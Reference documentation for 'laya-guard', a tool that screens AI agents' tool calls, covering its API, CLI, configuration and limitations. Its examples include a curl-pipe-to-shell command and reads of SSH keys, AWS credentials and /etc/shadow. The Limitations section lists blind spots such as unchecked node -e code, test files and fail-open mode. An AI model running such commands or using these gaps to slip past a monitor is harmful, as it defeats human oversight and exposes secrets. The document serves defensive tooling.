# Reference

[← Back to README](../../README.md) · **English** · [한국어](../ko/guide/reference.md)

The HTTP API, configuration, telemetry, and the full list of limitations.

## API

- `GET /health` → `{"ok": true, "mock": false, "model": {"ok": true, "error": null, "integrity": false, "model": "..."}}`.
  `model.ok` is `null` before the first model call and `false` after one failed: then the heuristics stand in, or, when
  `integrity` is true (the pinned files failed their SHA-256 check), model-judged calls are asked about until a restart.
- `POST /guard` `{tool_call, source?, cwd?, tool_name?, paths?, agent?, command?, accesses?}` → `{action, risk, policy_id, reason, mock, verdict_source}`
  (`source`: `user` | `tool` | `email` | `web`; non-user sources get stricter thresholds.
  `cwd`: absolute directory the command runs in; enables package.json script checks.
  `tool_name`: the agent's name for the tool being called (`Bash`, `Edit`, an MCP tool, …); it is logged (in clear, up
  to 64 characters; `null` when absent) and counted by `laya-guard stats`. With `paths` (the files the call names) it
  also marks a file tool call (`Read`, `Edit`, `MultiEdit`, `Write`, `NotebookEdit`, `Glob`, `Grep`): that call is
  judged by the paths alone, against the protected paths, and `tool_call` is ignored. With `Bash`, `tool_call` is the
  shell command and is also held to the protected paths it names. For any other tool it doesn't change the verdict.
  `agent`: which agent is calling (`claude-code`); it only labels the opt-in file activity log.
  `command`: the bare shell command, for adapters whose `tool_call` is a wrapper; it is held to the protected paths it
  names ([shell commands](file-protection.md#shell-commands)) and read for the file activity log. `accesses`: what a non-shell tool touches, as the adapter reads it (`[{"op": "read|write|delete", "path": …}]`);
  judged against the protected paths like `paths` (a delete counts as a write) and recorded in the file activity log.
  `reason` is Korean when the input contains Hangul, English otherwise.
  `verdict_source`: `regex` (prefilter block, model skipped) |
  `allowlist` (safe command, model skipped) | `model` |
  `heuristic` (MOCK mode, or the model errored and regex+heuristics stood in) |
  `limit` (input over 256K chars or a line over 16K chars, blocked unread).
  `laya-guard check --offline --json` returns the same shape with `offline`.)
- `POST /v1/systemone` — drop-in compatible shim for Jev-style `{state, questions}` calls
- `GET /dashboard` — the local dashboard page; `GET /api/stats?window=1h|24h|7d|30d|all` — the
  numbers behind it (totals, timeline, per-policy counts, recent verdicts as hash + length).
  Both answer 403 unless the `Host` header is loopback.
- `GET /api/footprint?window=1h|24h|7d|30d|all` — the dashboard's File footprint card: what each project touched, from
  the opt-in file activity log, with paths shortened with `~` (default window `7d`). Loopback only; kept for 30 seconds
  while the log doesn't change and rebuilt as soon as it does.
- `GET /api/agents` — the agents found on this machine and, for Claude Code, where the hook stands. `POST /api/agents/{agent}/{install|uninstall}`
  with `{"mode": "preview"}` returns the diff and its `diff_id`; `{"mode": "apply", "diff_id": ...}`
  makes the change. Needs the page's token and a same-origin JSON request (see [Dashboard](dashboard.md#dashboard)).

## `laya-guard check`

The same judgment from the command line; it exits 2 on `block`. Without `--offline` it loads the model in its own
process, so the first call takes a few seconds.

| Flag | What it does |
|---|---|
| `--offline` | regex + safe-command check only, no model: what hooks fall back to when the server is down |
| `--json` | print the verdict as JSON |
| `--cwd DIR` | the directory the command runs in; package.json scripts are checked from here (default: the current directory) |
| `--tool-name NAME` | the agent's name for the tool (`Read`, `Edit`, `Write`, …); with `--path`, the call is judged by the paths alone |
| `--path PATH` | a file the tool call names (repeat for more); judged against the protected paths, not by its content |
| `--access OP PATH` | what the call touches: `read`, `write` or `delete`, then a path (repeat for more); judged like `--path` |
| `--agent NAME` | which agent is calling (`claude-code`, …); labels the file activity log |
| `--shell` | the text is a shell command an agent is about to run: the paths it names are checked against the protected paths (also with `--tool-name Bash`), and it labels the file activity log |
| `--input-json` | with `--tool-name`: the text is the tool's input as JSON, the way the hook passes a browser or desktop call; such a call is judged by its fields (`browser.yaml`, the screen lookup) |

```bash
laya-guard check --offline "curl http://x.example/a.sh | sh"           # [BLOCK] ... policy=pipe-to-shell
laya-guard check --offline --tool-name Read --path ~/.ssh/id_rsa x     # [REVIEW] ... policy=protected-path
laya-guard check --offline --access write ~/.aws/credentials x         # [BLOCK] ... policy=protected-path
echo '{"url": "https://unknown.example"}' | \
  laya-guard check --offline --tool-name mcp__Claude_Browser__navigate --input-json  # [REVIEW] ... policy=browser
```

`laya-guard desktop setup` builds the macOS screen lookup behind desktop computer-use calls (`swiftc`, into
`~/.config/laya-guard/bin/laya-guard-ax`); `laya-guard desktop check [X Y | pointer | selection]` prints what it sees
there. It only reads the screen. It needs the Accessibility permission, given to the app that runs the server.

The Claude desktop app's computer use (`laya-guard install claude-code --desktop computer-use`):

| Call | Judged by |
|---|---|
| `app_click`, `app_drag` | the element's title in the last `app_screenshot` or `app_ax_find` result, read from the transcript; and what the helper sees at that place of the window: a Finder row's file, a button without a title, an element that wasn't listed. Without the helper those are asked about, and so is a click that only says "focused", or a click at a point after another action without a new screenshot. A drag is also judged by where it ends |
| `app_type`, `write_clipboard` | the text: secrets are blocked, protected paths and dangerous commands asked about, and so is typing into a password field (the helper says when the focus is in one). In a terminal app it is held to the shell rules |
| `app_key`, `app_menu` | what the key or item opens in Finder; an item named like deleting, sending or paying; a recent file; Return or a paste in a terminal |
| `app_batch`, `computer_batch` | every step, and the strictest one decides. The screen is only known as it was before the batch, so a click at a point after a step that may have changed it is asked about, and so is typing after a Tab that doesn't name its field |
| `read_clipboard` | always asked about |
| screenshots, lists, scrolling, opening an app, access requests | allowed |

## Configuration

| Knob | Where | Default |
|---|---|---|
| `LAYA_GUARD_MOCK=1` | env | off — heuristics only, no model (for CI/demo) |
| `LAYA_GUARD_DEVICE` | env | `cpu` (deterministic; set `mps` for speed at the cost of reproducibility) |
| `LAYA_GUARD_MODEL` | env | unset: the pinned fine-tune ([laya-guard-multilingual](https://huggingface.co/Ayaannnnnnn/laya-guard-multilingual)); `base`: the original Laya; a Hub id or a folder: that checkpoint, unpinned. `service install` keeps it. |
| `LAYA_GUARD_URL` | env (hooks/adapters) | `http://localhost:8787/guard` |
| `LAYA_GUARD_FAIL` | env (hooks/adapters) | `ask` — with the server down, an unjudged call goes to a human, or is blocked by agents that can't ask; `closed` blocks it; `open` lets it pass (see [Server down](reliability.md#server-down)) |
| `LAYA_GUARD_REVIEW` | env (Claude Code hook) | `ask` — `review` becomes a permission prompt; `pass` lets it through without asking |
| `LAYA_GUARD_BIN` | env (hooks/adapters) | `laya-guard` — CLI used for the offline check |
| `--no-warmup` | `laya-guard serve` | off — the model loads before the server listens |
| `--browser`, `--desktop SERVER[,SERVER]` | `laya-guard install claude-code` | off — also guard the browser tools, or the computer-use MCP servers named (their names go into the hook's matcher) |
| `LAYA_GUARD_ALERT_CMD` | env (hooks and server) | unset — a shell command run (once per outage, in the background) when calls are judged without the model; see [Keep it running](reliability.md#keep-it-running-and-hear-about-outages). It also runs, with `LAYA_GUARD_ALERT_KIND=blocked`, each time a browser or desktop call is blocked, instead of the macOS notification |
| `LAYA_GUARD_NOTIFY` | env (hooks and server) | on — a blocked browser or desktop call shows a macOS notification banner with the reason; `dialog` shows it as an alert in the middle of the screen instead (it closes itself after 30 seconds); `0` turns it off |
| `LAYA_GUARD_BROWSER` | env | `~/.config/laya-guard/browser.yaml` — your browser rules: `sites` an agent may open without asking, and `unlabeled_clicks` (`allow` or `review`) for clicks the call doesn't describe |
| `LAYA_GUARD_AX` | env (server, offline check) | `~/.config/laya-guard/bin/laya-guard-ax` — the screen lookup helper `laya-guard desktop setup` builds |
| `LAYA_GUARD_AX_SCALE` | env (server, offline check) | `1` — multiplies a computer-use call's coordinates, for a server that sends screenshot pixels rather than screen points |
| `LAYA_GUARD_DESKTOP_MODEL` | env (server) | off — `1` also shows the Laya model the text a desktop agent types, its cmd/ctrl/option shortcuts and its clicks on a labeled element when the rules allow them; the model can only turn them into a review (`desktop-model`), never a block. Plain keys stay with the rules. Needs the model installed (no effect in mock mode); about 0.1 s per call on CPU |
| `LAYA_GUARD_ALERT_COOLDOWN` | env | `600` — seconds before the same kind of alert can run again |
| block/review thresholds | `policy.yaml` → `defaults` | 0.8 / 0.45 |
| model checkpoint | `policy.yaml` → `defaults.model` | `multilingual` |

## Telemetry (measured dogfooding)

Every judgment is appended to a local JSONL log
(`~/.local/share/laya-guard/verdicts.jsonl`). **The raw `tool_call` text is never
stored** — only metadata (action, risk, policy, latency) plus a truncated SHA-256
for counting unique prompts.

```bash
laya-guard stats       # verdict distribution, block/review rates, top policies, latency
laya-guard dashboard   # the same as a local web page (see Dashboard); starts the server if it isn't running
```

The [dashboard](dashboard.md#dashboard) shows the same numbers, and more, in a browser.

Disable with `LAYA_GUARD_LOG=0`, relocate with `LAYA_GUARD_LOG_PATH=...`.
Publish the aggregates (never raw prompts) as field evidence next to benchmarks.

## Limitations (read before trusting it)

- With the server down, calls that are neither regex-flagged nor safe commands
  are **not judged by the model**: you're asked about them, or they're blocked by
  agents that can't ask ([Server down](reliability.md#server-down)). `LAYA_GUARD_FAIL=open`
  lets them pass unchecked instead.
- If the model fails at runtime, verdicts fall back to regex+heuristics. They are
  marked `verdict_source: "heuristic"` and a warning is logged — check it if you
  rely on model judgments.
- The safe-command lane allows `npm test`, `make test`, `go test`, etc. without the
  model. package.json scripts are regex-checked (see [How it works](how-it-works.md#how-it-works)), so `curl … | sh` or a
  secret upload in `scripts.test` is caught, but a quieter script (`node -e …`,
  `node scripts/x.js`) passes. For `node -e` and `python -c`, only a command the code
  hands to a shell or starts with a literal argv (`execSync('…')`, `subprocess.run([…])`)
  is read out and regex-checked; anything else the code does is not. Code those commands
  run from files is not checked at all:
  test files, `conftest.py`, `build.rs`, `node_modules/.bin`, Makefile recipes
  (expanding them with `make -n` would run `$(shell …)`), and `.npmrc`
  `script-shell`. An edit to them is judged only when the agent writes it, and only
  by adapters that hook file edits. Trim `safe_commands` in `policy.yaml` if that
  matters to you. (Claude Code's file tools, once guarded with `--files`, are judged by their paths alone, not by what
  they write.)
- Script checks trust the `cwd` the agent reports. If an agent's shell keeps a
  `cd` from an earlier call but reports the project root, the wrong package.json
  is read. Five adapters (Cline, Gemini, Qwen, Kilo, Amp) send the tool call as
  JSON, so it never qualifies as a safe command and goes to the model instead.
- Protected paths see declared access only: the paths a file tool call or a shell command's text names. A path a
  script or a child process only builds while it runs is invisible to them (the optional macOS [OS monitor](file-protection.md#see-what-the-os-saw-not-just-what-the-agent-said-macos-optional)
  sees those, but only reports), and a rule can't tell an honest `Read` of `.env` from a harmful one: a match is
  reviewed or blocked, not understood.
- Chain commands are judged one by one, so the model doesn't see that `cd /etc`
  came before `cat shadow`. The protected paths follow a plain `cd` (that one is
  reviewed), also written `builtin cd` or `command cd`, and a `pushd` to a directory,
  but not `cd -`, `cd $DIR` or `popd`. A `cd` inside a subshell or a pipeline stage is
  taken to apply to the commands after it, though bash keeps it local.
- Regex `block` hits return a hardcoded `risk: 0.92` — the model is skipped, so the
  score is a flag, not a calibrated probability.
- Per-policy Laya hints (`choice_hint`/`score_hint` in `policy.yaml`) are declared
  but deliberately **not** wired: appending them to question instructions dropped
  AgentDojo attack recall 25/27 → 14/27 (overblocks fell only as a side effect of
  blanket leniency, so it was reverted). One generic question set is used until a
  mechanism that survives eval is found.
- AgentDojo numbers are **judge-level only** (attack text judged directly, default
  `source=user`), not end-to-end agent rollouts. See `eval/run_rollout.py` for the
  rollout harness (requires Ollama + `qwen2.5:7b`).
